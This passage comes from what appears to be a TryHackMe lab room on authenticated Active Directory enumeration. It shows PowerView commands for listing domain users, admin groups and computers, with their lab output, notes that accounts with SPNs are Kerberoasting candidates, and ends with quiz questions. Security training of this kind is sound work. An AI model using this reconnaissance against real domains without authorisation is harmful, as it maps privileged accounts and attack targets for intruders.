accountexpires         : 01/01/1601 00:00:00
countrycode            : 0
whenchanged            : 14/05/2025 14:36:39
instancetype           : 4
objectguid             : dafecc0e-a826-483b-a12d-b253596507af
lastlogon              : 16/05/2025 20:50:57
lastlogoff             : 01/01/1601 00:00:00
objectcategory         : CN=Person,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
dscorepropagationdata  : {02/04/2025 15:49:41, 02/04/2025 15:49:41, 02/04/2025 15:14:22, 01/01/1601 18:12:16}
memberof               : {CN=Group Policy Creator Owners,CN=Users,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc, CN=Enterprise        
                         Admins,CN=Users,DC=tryhackme,DC=loc, CN=Schema Admins,CN=Users,DC=tryhackme,DC=loc...}
whencreated            : 02/04/2025 15:13:15
iscriticalsystemobject : True
badpwdcount            : 0
cn                     : Administrator
useraccountcontrol     : NORMAL_ACCOUNT, DONT_EXPIRE_PASSWORD
usncreated             : 8196
primarygroupid         : 513
pwdlastset             : 30/04/2025 16:34:11
usnchanged             : 81962
```

`PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Get-DomainUser *admin*

logoncount             : 101
badpasswordtime        : 01/05/2025 12:59:29
description            : Built-in account for administering the computer/domain
distinguishedname      : CN=Administrator,CN=Users,DC=tryhackme,DC=loc
objectclass            : {top, person, organizationalPerson, user}
lastlogontimestamp     : 14/05/2025 15:36:39
name                   : Administrator
objectsid              : S-1-5-21-1966530601-3185510712-10604624-500
samaccountname         : Administrator
logonhours             : {255, 255, 255, 255...}
admincount             : 1
codepage               : 0
samaccounttype         : USER_OBJECT
accountexpires         : 01/01/1601 00:00:00
countrycode            : 0
whenchanged            : 14/05/2025 14:36:39
instancetype           : 4
objectguid             : dafecc0e-a826-483b-a12d-b253596507af
lastlogon              : 16/05/2025 20:50:57
lastlogoff             : 01/01/1601 00:00:00
objectcategory         : CN=Person,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
dscorepropagationdata  : {02/04/2025 15:49:41, 02/04/2025 15:49:41, 02/04/2025 15:14:22, 01/01/1601 18:12:16}
memberof               : {CN=Group Policy Creator Owners,CN=Users,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc, CN=Enterprise        
                         Admins,CN=Users,DC=tryhackme,DC=loc, CN=Schema Admins,CN=Users,DC=tryhackme,DC=loc...}
whencreated            : 02/04/2025 15:13:15
iscriticalsystemobject : True
badpwdcount            : 0
cn                     : Administrator
useraccountcontrol     : NORMAL_ACCOUNT, DONT_EXPIRE_PASSWORD
usncreated             : 8196
primarygroupid         : 513
pwdlastset             : 30/04/2025 16:34:11
usnchanged             : 81962`In comparison, net user /domain only lists the usernames with limited formatting and filtering. Furthermore, because PowerView uses PowerShell,

`net user /domain`Similar to Get-DomainUser, we can use Get-DomainGroup (or Get-NetGroup) to get a list of all the groups created on the Active Directory domain. Furthermore, we can filter out input by specifying our criteria. For instance, to show groups with “admin” in their name, we can use Get-DomainGroup "*admin*"

`Get-DomainGroup``Get-NetGroup``Get-DomainGroup "*admin*"`
```text
PS C:\Users\Strategos\Downloads\PowerSploit-master\Recon> Get-DomainGroup "*admin*"

grouptype              : CREATED_BY_SYSTEM, DOMAIN_LOCAL_SCOPE, SECURITY
admincount             : 1
iscriticalsystemobject : True
samaccounttype         : ALIAS_OBJECT
samaccountname         : Administrators
whenchanged            : 30/04/2025 15:30:54
objectsid              : S-1-5-32-544
objectclass            : {top, group}
cn                     : Administrators
usnchanged             : 21195
systemflags            : -1946157056
name                   : Administrators
dscorepropagationdata  : {02/04/2025 15:49:41, 02/04/2025 15:14:22, 01/01/1601 00:04:16}
description            : Administrators have complete and unrestricted access to the computer/domain 
distinguishedname      : CN=Administrators,CN=Builtin,DC=tryhackme,DC=loc
member                 : {CN=drgonz0,OU=IT,OU=People,DC=tryhackme,DC=loc, CN=empanadal0v3r,OU=IT,OU=People,DC=tryhackme,DC=loc,
                         CN=Strategos,OU=IT,OU=People,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc...}
usncreated             : 8199
whencreated            : 02/04/2025 15:13:15
instancetype           : 4
objectguid             : 124e52db-53be-4d69-b30b-3b283ffeb8ad
objectcategory         : CN=Group,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
[...]
```

`PS C:\Users\Strategos\Downloads\PowerSploit-master\Recon> Get-DomainGroup "*admin*"

grouptype              : CREATED_BY_SYSTEM, DOMAIN_LOCAL_SCOPE, SECURITY
admincount             : 1
iscriticalsystemobject : True
samaccounttype         : ALIAS_OBJECT
samaccountname         : Administrators
whenchanged            : 30/04/2025 15:30:54
objectsid              : S-1-5-32-544
objectclass            : {top, group}
cn                     : Administrators
usnchanged             : 21195
systemflags            : -1946157056
name                   : Administrators
dscorepropagationdata  : {02/04/2025 15:49:41, 02/04/2025 15:14:22, 01/01/1601 00:04:16}
description            : Administrators have complete and unrestricted access to the computer/domain 
distinguishedname      : CN=Administrators,CN=Builtin,DC=tryhackme,DC=loc
member                 : {CN=drgonz0,OU=IT,OU=People,DC=tryhackme,DC=loc, CN=empanadal0v3r,OU=IT,OU=People,DC=tryhackme,DC=loc,
                         CN=Strategos,OU=IT,OU=People,DC=tryhackme,DC=loc, CN=Domain Admins,CN=Users,DC=tryhackme,DC=loc...}
usncreated             : 8199
whencreated            : 02/04/2025 15:13:15
instancetype           : 4
objectguid             : 124e52db-53be-4d69-b30b-3b283ffeb8ad
objectcategory         : CN=Group,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
[...]`Without access to this PowerView command, one must resort to net group. Although net group /domain will list all the domain groups, it will be just a list; another command is necessary to fetch further information, such as net group "Domain Admins" /domain.

`net group /domain``net group "Domain Admins" /domain`Now that you have tried Get-DomainUser and Get-DomainGroup, can you guess the command to enumerate the computers joined to the domain? You are right if you thought Get-DomainComputer (or Get-NetComputer).

`Get-DomainComputer``Get-NetComputer`
```text
PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Get-DomainComputer 

pwdlastset                    : 02/05/2025 17:05:27
logoncount                    : 192
msds-generationid             : {57, 144, 38, 236...}
serverreferencebl             : CN=DC,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=tryhackme,DC=loc
badpasswordtime               : 01/01/1601 00:00:00
distinguishedname             : CN=DC,OU=Domain Controllers,DC=tryhackme,DC=loc
objectclass                   : {top, person, organizationalPerson, user...}
lastlogontimestamp            : 09/05/2025 18:27:37
name                          : DC
objectsid                     : S-1-5-21-1966530601-3185510712-10604624-1008
samaccountname                : DC$
localpolicyflags              : 0
codepage                      : 0
samaccounttype                : MACHINE_ACCOUNT
whenchanged                   : 09/05/2025 17:27:37
accountexpires                : NEVER
countrycode                   : 0
operatingsystem               : Windows Server 2019 Datacenter
instancetype                  : 4
msdfsr-computerreferencebl    : CN=DC,CN=Topology,CN=Domain System Volume,CN=DFSR-GlobalSettings,CN=System,DC=tryhackme,DC=loc
objectguid                    : cb0872a5-b418-4354-961e-6ee4bf96efff
operatingsystemversion        : 10.0 (17763)
lastlogoff                    : 01/01/1601 00:00:00
objectcategory                : CN=Computer,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
dscorepropagationdata         : {02/04/2025 15:14:22, 01/01/1601 00:00:01}
serviceprincipalname          : {Dfsr-12F9A27C-BF97-4787-9364-D31B6C55EB04/DC.tryhackme.loc, ldap/DC.tryhackme.loc/ForestDnsZones.tryhackme.loc,  
                                ldap/DC.tryhackme.loc/DomainDnsZones.tryhackme.loc, TERMSRV/DC...}
usncreated                    : 12293
lastlogon                     : 16/05/2025 20:44:34
badpwdcount                   : 0
cn                            : DC
useraccountcontrol            : SERVER_TRUST_ACCOUNT, TRUSTED_FOR_DELEGATION
whencreated                   : 02/04/2025 15:14:21
primarygroupid                : 516
iscriticalsystemobject        : True
msds-supportedencryptiontypes : 28
usnchanged                    : 61470
ridsetreferences              : CN=RID Set,CN=DC,OU=Domain Controllers,DC=tryhackme,DC=loc
dnshostname                   : DC.tryhackme.loc
```

`PS C:\Users\asrepuser1\Downloads\PowerSploit-master\Recon> Get-DomainComputer 

pwdlastset                    : 02/05/2025 17:05:27
logoncount                    : 192
msds-generationid             : {57, 144, 38, 236...}
serverreferencebl             : CN=DC,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=tryhackme,DC=loc
badpasswordtime               : 01/01/1601 00:00:00
distinguishedname             : CN=DC,OU=Domain Controllers,DC=tryhackme,DC=loc
objectclass                   : {top, person, organizationalPerson, user...}
lastlogontimestamp            : 09/05/2025 18:27:37
name                          : DC
objectsid                     : S-1-5-21-1966530601-3185510712-10604624-1008
samaccountname                : DC$
localpolicyflags              : 0
codepage                      : 0
samaccounttype                : MACHINE_ACCOUNT
whenchanged                   : 09/05/2025 17:27:37
accountexpires                : NEVER
countrycode                   : 0
operatingsystem               : Windows Server 2019 Datacenter
instancetype                  : 4
msdfsr-computerreferencebl    : CN=DC,CN=Topology,CN=Domain System Volume,CN=DFSR-GlobalSettings,CN=System,DC=tryhackme,DC=loc
objectguid                    : cb0872a5-b418-4354-961e-6ee4bf96efff
operatingsystemversion        : 10.0 (17763)
lastlogoff                    : 01/01/1601 00:00:00
objectcategory                : CN=Computer,CN=Schema,CN=Configuration,DC=tryhackme,DC=loc
dscorepropagationdata         : {02/04/2025 15:14:22, 01/01/1601 00:00:01}
serviceprincipalname          : {Dfsr-12F9A27C-BF97-4787-9364-D31B6C55EB04/DC.tryhackme.loc, ldap/DC.tryhackme.loc/ForestDnsZones.tryhackme.loc,  
                                ldap/DC.tryhackme.loc/DomainDnsZones.tryhackme.loc, TERMSRV/DC...}
usncreated                    : 12293
lastlogon                     : 16/05/2025 20:44:34
badpwdcount                   : 0
cn                            : DC
useraccountcontrol            : SERVER_TRUST_ACCOUNT, TRUSTED_FOR_DELEGATION
whencreated                   : 02/04/2025 15:14:21
primarygroupid                : 516
iscriticalsystemobject        : True
msds-supportedencryptiontypes : 28
usnchanged                    : 61470
ridsetreferences              : CN=RID Set,CN=DC,OU=Domain Controllers,DC=tryhackme,DC=loc
dnshostname                   : DC.tryhackme.loc`
### More Examples

There are many other examples where PowerView can be pretty handy. We will mention a few more examples:

- Get-DomainUser -AdminCount will return the list of domain users that have administrator privileges.
- Get-DomainUser -SPN lists the accounts with non-null service principal names (SPN). These can be considered for Kerberoasting attacks.

`Get-DomainUser -AdminCount``Get-DomainUser -SPN`We recommend the official documentation
(opens in new tab)
to explore more commands and options.

How many computer accounts were you able to find?

How many groups did Get-DomainGroup "*admin*" return?


# Task 6
Conclusion

This room followed the AD: Basic Enumeration room. In this room, we focused on various enumeration and reconnaissance activities that require an authenticated account.

We have explored various command-line tools, such as the NET command suite and two PowerShell modules: Microsoft’s ActiveDirectory and PowerSploit’s PowerView modules. We also used BloodHound to visualize various relationships in Active Directory.

I have taken note of the various tools present in this room.

